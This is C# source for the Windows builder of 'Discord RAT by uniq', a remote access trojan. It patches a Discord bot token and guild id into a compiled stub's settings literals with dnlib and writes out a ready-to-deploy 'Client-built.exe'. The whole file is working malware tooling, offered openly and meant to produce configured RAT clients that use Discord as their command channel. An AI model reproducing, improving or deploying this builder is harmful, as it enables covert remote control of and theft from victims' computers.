using dnlib.DotNet;
using dnlib.DotNet.Emit;
using System;
using System.Collections.Generic;
using System.Drawing;
using System.IO;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace builder
{
    /// <summary>
    /// Builds a client payload: loads the compiled stub, rewrites the two settings literals
    /// and writes <c>Client-built.exe</c> to the chosen folder.
    /// </summary>
    internal partial class Form1 : DarkForm
    {
        private const string StubName = "Discord rat.exe";
        private const string OutputName = "Client-built.exe";
        private const string SettingsType = "Discord_rat.settings";

        private bool suppressingGuildEvents;
        private bool building;

        public Form1()
        {
            InitializeComponent();
            SetTitleText("Discord RAT by uniq - builder");
            outBox.Value = Environment.CurrentDirectory;
            WireEvents();
            ValidateGuild();
        }

        /// <summary>Wires every control once, after the designer has built the tree.</summary>
        private void WireEvents()
        {
            revealButton.Click += delegate
            {
                tokenBox.Masked = !tokenBox.Masked;
                revealButton.Text = tokenBox.Masked ? "Show" : "Hide";
            };

            guildBox.ValueChanged += delegate
            {
                if (suppressingGuildEvents)
                {
                    return;
                }
                // Numeric only: a channel snowflake has no other characters.
                string digits = string.Empty;
                foreach (char c in guildBox.Value)
                {
                    if (c >= '0' && c <= '9')
                    {
                        digits += c;
                    }
                }
                if (digits.Length > 20)
                {
                    digits = digits.Substring(0, 20);
                }
                if (digits != guildBox.Value)
                {
                    suppressingGuildEvents = true;
                    guildBox.Value = digits;
                    suppressingGuildEvents = false;
                }
                ValidateGuild();
            };

            browseButton.Click += delegate
            {
                string picked = DarkFolderBrowser.Browse(this, outBox.Value);
                if (!string.IsNullOrEmpty(picked))
                {
                    outBox.Value = picked;
                }
            };

            buildButton.Click += BuildButton_Click;
        }

        /// <summary>Live 18-20 digit check. Paints the error underline and hint while invalid.</summary>
        private bool ValidateGuild()
        {
            string value = guildBox.Value;
            bool invalid = value.Length > 0 && (value.Length < 18 || value.Length > 20);
            guildBox.Invalid = invalid;
            if (value.Length == 0)
            {
                guildHint.ForeColor = Theme.TextSecondary;
                guildHint.Text = "18-20 digits";
            }
            else if (invalid)
            {
                guildHint.ForeColor = Theme.Error;
                guildHint.Text = value.Length + " digits - expected 18-20";
            }
            else
            {
                guildHint.ForeColor = Theme.Success;
                guildHint.Text = value.Length + " digits - valid";
            }
            return !invalid && value.Length > 0;
        }

        /// <summary>Writes the status line in the palette colour for the outcome.</summary>
        private void SetStatus(string text, Color color)
        {
            statusLabel.ForeColor = color;
            statusLabel.Text = text;
        }

        private async void BuildButton_Click(object sender, EventArgs e)
        {
            if (building)
            {
                return;
            }
            string token = tokenBox.Value.Trim();
            string guild = guildBox.Value.Trim();
            if (token.Length < 20)
            {
                SetStatus("Bot token is missing or too short.", Theme.Error);
                DarkDialog.Show(this, "Build failed", "Bot token is missing or too short.", DialogKind.Error);
                return;
            }
            if (!ValidateGuild())
            {
                SetStatus("Guild id must be 18-20 digits.", Theme.Error);
                DarkDialog.Show(this, "Build failed", "Guild id must be 18-20 digits.", DialogKind.Error);
                return;
            }
            string folder = outBox.Value.Trim();
            if (folder.Length == 0 || !Directory.Exists(folder))
            {
                SetStatus("Output folder does not exist.", Theme.Error);
                DarkDialog.Show(this, "Build failed", "Output folder does not exist.", DialogKind.Error);
                return;
            }
            string stub = ResolveStub();
            if (stub == null)
            {
                SetStatus("Payload stub not found.", Theme.Error);
                DarkDialog.Show(
                    this,
                    "Build failed",
                    "Payload stub not found. Build the payload project so that " + StubName + " sits in a Release folder next to the builder.",
                    DialogKind.Error);
                return;
            }

            string outPath = Path.Combine(folder, OutputName);
            SetBuilding(true);
            SetStatus("Building " + outPath, Theme.TextSecondary);
            try
            {
                await Task.Run(delegate { Patch(stub, outPath, token, guild); });
                SetStatus("Built to " + outPath, Theme.Success);
                DarkDialog.Show(this, "Build complete", "Written to:\n" + outPath, DialogKind.Success);
            }
            catch (Exception error)
            {
                SetStatus("Build failed: " + error.Message, Theme.Error);
                DarkDialog.Show(this, "Build failed", error.Message, DialogKind.Error);
            }
            finally
            {
                SetBuilding(false);
            }
        }

        /// <summary>Locks the form while a build runs and spins the accent progress arc.</summary>
        private void SetBuilding(bool active)
        {
            building = active;
            spinner.Active = active;
            buildButton.Enabled = !active;
            buildButton.Text = active ? "Building" : "Build";
            tokenBox.ReadOnly = active;
            guildBox.ReadOnly = active;
            outBox.ReadOnly = active;
            browseButton.Enabled = !active;
            revealButton.Enabled = !active;
        }

        /// <summary>
        /// Finds the compiled stub. The upstream builder only looked at
        /// <c>CurrentDirectory\Release</c>, which misses a normal Release build.
        /// </summary>
        private static string ResolveStub()
        {
            string baseDir = AppDomain.CurrentDomain.BaseDirectory;
            string[] candidates =
            {
                Path.Combine(baseDir, "Release", StubName),
                Path.Combine(baseDir, StubName),
                Path.Combine(Environment.CurrentDirectory, "Release", StubName),
                Path.Combine(Environment.CurrentDirectory, StubName),
                Path.GetFullPath(Path.Combine(baseDir, @"..\..\..\..\Discord rat\bin\Release", StubName))
            };
            foreach (string candidate in candidates)
            {
                if (File.Exists(candidate))
                {
                    return candidate;
                }
            }
            return null;
        }

        /// <summary>
        /// Rewrites the two <c>ldstr</c> operands in <c>settings</c>. Setting them by index
        /// breaks if the compiler ever reorders the field initialisers, so the literals are
        /// located by opcode instead.
        /// </summary>
        private static void Patch(string stub, string outPath, string token, string guild)
        {
            AssemblyDef assembly = AssemblyDef.Load(stub);
            TypeDef settings = FindSettingsType(assembly);
            if (settings == null)
            {
                throw new InvalidOperationException("Stub has no " + SettingsType + " type.");
            }
            MethodDef initializer = settings.FindMethod(".cctor");
            if (initializer == null || initializer.Body == null)
            {
                throw new InvalidOperationException("Stub settings type has no static constructor.");
            }
            List<Instruction> literals = new List<Instruction>();
            foreach (Instruction instruction in initializer.Body.Instructions)
            {
                if (instruction.OpCode == OpCodes.Ldstr)
                {
                    literals.Add(instruction);
                }
            }
            if (literals.Count < 2)
            {
                throw new InvalidOperationException("Stub settings type does not hold two string literals.");
            }
            literals[0].Operand = token;
            literals[1].Operand = guild;
            assembly.Write(outPath);
        }

        /// <summary>The single module that carries the settings type.</summary>
        private static TypeDef FindSettingsType(AssemblyDef assembly)
        {
            foreach (ModuleDef module in assembly.Modules)
            {
                foreach (TypeDef type in module.GetTypes())
                {
                    if (type.FullName == SettingsType)
                    {
                        return type;
                    }
                }
            }
            return null;
        }
    }
}
